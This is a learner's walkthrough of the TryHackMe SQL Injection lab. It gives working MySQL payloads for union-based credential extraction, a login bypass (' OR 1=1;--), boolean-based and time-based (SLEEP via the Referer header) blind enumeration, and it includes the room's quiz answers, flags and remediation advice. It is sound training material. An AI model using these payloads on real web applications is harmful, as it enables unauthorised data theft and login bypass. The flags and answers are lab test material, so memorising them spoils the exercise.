# THM - SQL Injection

> [!NOTE]
> **Key Takeaway**
>
> Completed all four sequential SQLi lab levels on TryHackMe—progressing from **In-Band Union-Based extraction** (`sqli_one`), **Blind Authentication Bypass**, **Boolean-Based Blind character enumeration** (`sqli_three`), to **Time-Based Blind injection via HTTP `Referer` header** (`sqli_four`)—alongside Out-of-Band concepts and prepared-statement remediation.

## Room Overview

- **Platform:** TryHackMe — SQL Injection
- **Target:** Mock multi-level web application (`http://MACHINE_IP/level1` – `level4` / `https://website.thm`)
- **Database Engine:** MySQL
- **Prerequisites:** SQL basics (`SELECT`, `FROM`, `WHERE`, `ORDER BY`)
- **Concept Reference:** SQL Injection (SQLi)

```mermaid
flowchart LR
    L1["Level 1: Union-Based (In-Band)\n?id= parameter -> staff_users"] --> L2["Level 2: Auth Bypass (Blind)\nLogin form -> ' OR 1=1;--"]
    L2 --> L3["Level 3: Boolean-Based Blind\ncheckuser API -> LIKE char-by-char"]
    L3 --> L4["Level 4: Time-Based Blind\nReferer header -> SLEEP() timing"]
```

---

## Knowledge Check Answers

| Question | Verified Answer |
| :--- | :--- |
| What SQL statement combines results from two `SELECT` queries into one result set? | `UNION` |
| What built-in database contains metadata about all other databases, tables, and columns in MySQL? | `information_schema` |
| What character is commonly used as a first test when probing for SQL Injection? | `'` |
| What type of SQL Injection returns results directly in the web page? | `In-Band` |
| What subtype of In-Band SQLi relies on database error messages to extract information? | `Error-Based` |
| What SQL function returns the name of the current database in MySQL? | `database()` |
| What boolean condition is commonly injected to make a `WHERE` clause always evaluate to true? | `1=1` |
| What MySQL function causes a deliberate time delay in a query's response? | `SLEEP` |
| What protocol beginning with D is commonly used to exfiltrate data in Out-of-Band SQLi? | `DNS` |
| What MSSQL stored procedure can be used to trigger DNS lookups for data exfiltration? | `xp_dirtree` |
| What is the primary and most effective defence against SQL Injection? | `Prepared Statements` |

---

## Lab Walkthroughs & Flags

### Level 1 — Union-Based SQLi (In-Band)

- **Endpoint:** `https://website.thm/article?id=1`
- **Underlying Query:** `select * from article where id = <INPUT>`
- **Goal:** Extract Martin's password from the database and submit it to reveal Flag 1.

**Steps:**
1. **Determine column count:** Test `UNION SELECT` incrementally until the query succeeds without column-mismatch errors:
   ```sql
   1 UNION SELECT 1        -- Error
   1 UNION SELECT 1,2      -- Error
   1 UNION SELECT 1,2,3    -- Success (3 columns)
   ```
2. **Display injected output:** Use a non-existent ID (`0`) so only the `UNION` row renders on the page (`3` appears in the article content area):
   ```sql
   0 UNION SELECT 1,2,3
   ```
3. **Enumerate database name:**
   ```sql
   0 UNION SELECT 1,2,database()
   -- Result: sqli_one
   ```
4. **Enumerate tables in `sqli_one`:**
   ```sql
   0 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one'
   -- Reveals table: staff_users
   ```
5. **Enumerate columns in `staff_users`:**
   ```sql
   0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'
   -- Reveals columns: id, username, password
   ```
6. **Extract credentials:**
   ```sql
   0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
   ```
7. Locate **Martin**'s password in the rendered output and submit it via **Check Password**.

- **Flag 1:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{SQL_INJECTION_3840}</code></details>

---

### Level 2 — Authentication Bypass (Blind SQLi)

- **Endpoint:** `https://website.thm/login`
- **Underlying Query:** `select * from users where username='' and password='' LIMIT 1;`
- **Goal:** Bypass login without valid credentials.

**Payload:**
- **Username:** `' OR 1=1;-- `
- **Password:** *(any non-empty string, e.g., `anything`)*

**Resulting Query:**
```sql
select * from users where username='' OR 1=1;-- ' and password='anything' LIMIT 1;
```
- `username=''` evaluates false, `OR 1=1` forces the `WHERE` clause to always return true, and `;-- ` comments out the remaining `and password=...` check.
- The database returns the first user row and the app logs you in.

- **Flag 2:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{SQL_INJECTION_9581}</code></details>

---

### Level 3 — Boolean-Based Blind SQLi

- **Endpoints:**
  - API Oracle: `https://website.thm/checkuser?username=admin` (returns `{"taken":true}` or `{"taken":false}`)
  - Login form for discovered credentials
- **Underlying Query:** `select * from users where username = '%username%' LIMIT 1;`
- **Goal:** Enumerate credentials character-by-character using the `taken` boolean oracle and log in.

**Steps:**
1. **Confirm injection (wildcard always true):**
   ```sql
   admin123' UNION SELECT 1,2,3 where database() like '%';--
   -- {"taken":true}
   ```
2. **Enumerate database name (`sqli_three`):**
   ```sql
   admin123' UNION SELECT 1,2,3 where database() like 's%';--      -- true
   admin123' UNION SELECT 1,2,3 where database() like 'sq%';--     -- true
   ...
   admin123' UNION SELECT 1,2,3 where database() like 'sqli_three';-- -- true
   ```
3. **Enumerate table name (`users`) and columns (`username`, `password`):**
   ```sql
   admin123' UNION SELECT 1,2,3 FROM information_schema.tables WHERE table_schema = 'sqli_three' and table_name like 'u%';--
   admin123' UNION SELECT 1,2,3 FROM information_schema.columns WHERE table_name = 'users' and column_name like 'u%';--
   ```
4. **Extract username (`admin`) and password (`3845`):**
   ```sql
   admin123' UNION SELECT 1,2,3 from users where username like 'a%';--
   -- narrows to: admin
   admin123' UNION SELECT 1,2,3 from users where username='admin' and password like '3%';--
   -- narrows to: 3845
   ```
5. **Log in** on the bottom form with `admin` / `3845`.

- **Flag 3:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{SQL_INJECTION_1093}</code></details>

---

### Level 4 — Time-Based Blind SQLi

- **Injection Point:** HTTP `Referer` header
- **Feedback Channel:** Response timing only (identical response body, status, and headers for true/false)
- **Goal:** Deduce credentials via `SLEEP()` response delays and log in.

**Steps:**
1. **Find column count:**
   ```sql
   admin123' UNION SELECT SLEEP(5);--     -- immediate (wrong count)
   admin123' UNION SELECT SLEEP(5),2;--   -- 5s delay -> 2 columns
   ```
2. **Enumerate database name (`sqli_four`):**
   ```sql
   admin123' UNION SELECT SLEEP(5),2 where database() like 's%';--         -- 5s delay
   admin123' UNION SELECT SLEEP(5),2 where database() like 'sq%';--        -- 5s delay
   ...
   admin123' UNION SELECT SLEEP(5),2 where database() like 'sqli_four';--  -- 5s delay (exact match)
   ```
3. **Enumerate tables & columns:**
   ```sql
   admin123' UNION SELECT SLEEP(5),2 FROM information_schema.tables WHERE table_schema = 'sqli_four' and table_name like 'u%';--
   -- Reveals table: users (and columns username, password)
   ```
4. **Extract admin password (`4961`):**
   ```sql
   admin123' UNION SELECT SLEEP(3),2 from users where username='admin' and password like '4%';--
   -- 3s delays confirm: 4 -> 49 -> 496 -> 4961 (exact match without %)
   ```
5. **Log in** with `admin` / `4961`.

- **Flag 4:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{SQL_INJECTION_MASTER}</code></details>

---

## Personal Lab Debrief & Methodology Takeaways

### What Worked (Boolean Oracle Verification)
Constructed a `UNION`-based boolean probe against `information_schema`, confirming the injection channel, targeting the `sqli_three` schema, and establishing the true/false signal needed for blind metadata extraction:
1. Inject `UNION` into the username check.
2. Query `information_schema.tables` for `sqli_three`.
3. Probe table names with `LIKE` conditions.

### Area to Improve (Methodical Prefix Narrowing)
- **Observation:** Payloads jumped straight to table-name guesses without stepwise prefix narrowing, slowing confirmation of schema structure.
- **Why It Matters:** Methodical boolean enumeration reduces request volume and detection risk during blind SQL injection.
- **Target Flow:**
  1. Confirm injection with an always-true condition (`LIKE '%'`).
  2. Enumerate table names by character prefix (`'a%'`, `'b%'`, ..., `'u%'` → `'us%'`).
  3. Narrow columns and values sequentially with `LIKE` probes.

### Next Practice Focus
- [ ] **Practice time-based enumeration with fixed sleep delays:** Use `SLEEP`-based probes with a consistent delay to confirm prefix matches while filtering out network jitter.

---

## Lessons Learned & Next Steps

- **Manual vs. Automated:** In real engagements, `sqlmap` automates Boolean-Based and Time-Based enumeration; doing it manually clarifies column-count constraints, wildcard narrowing (`LIKE 'x%'` vs. exact `'x'`), and why latency causes false positives in time-based checks.
- **Remediation:** Replace string concatenation with **Prepared Statements (Parameterised Queries)**, pair with **allowlist input validation** (e.g., numeric ID checks), and apply **least privilege** to database service accounts.
- **Next Practice:** PortSwigger Web Security Academy — SQL Injection labs (Apprentice → Expert) per Web Exploitation.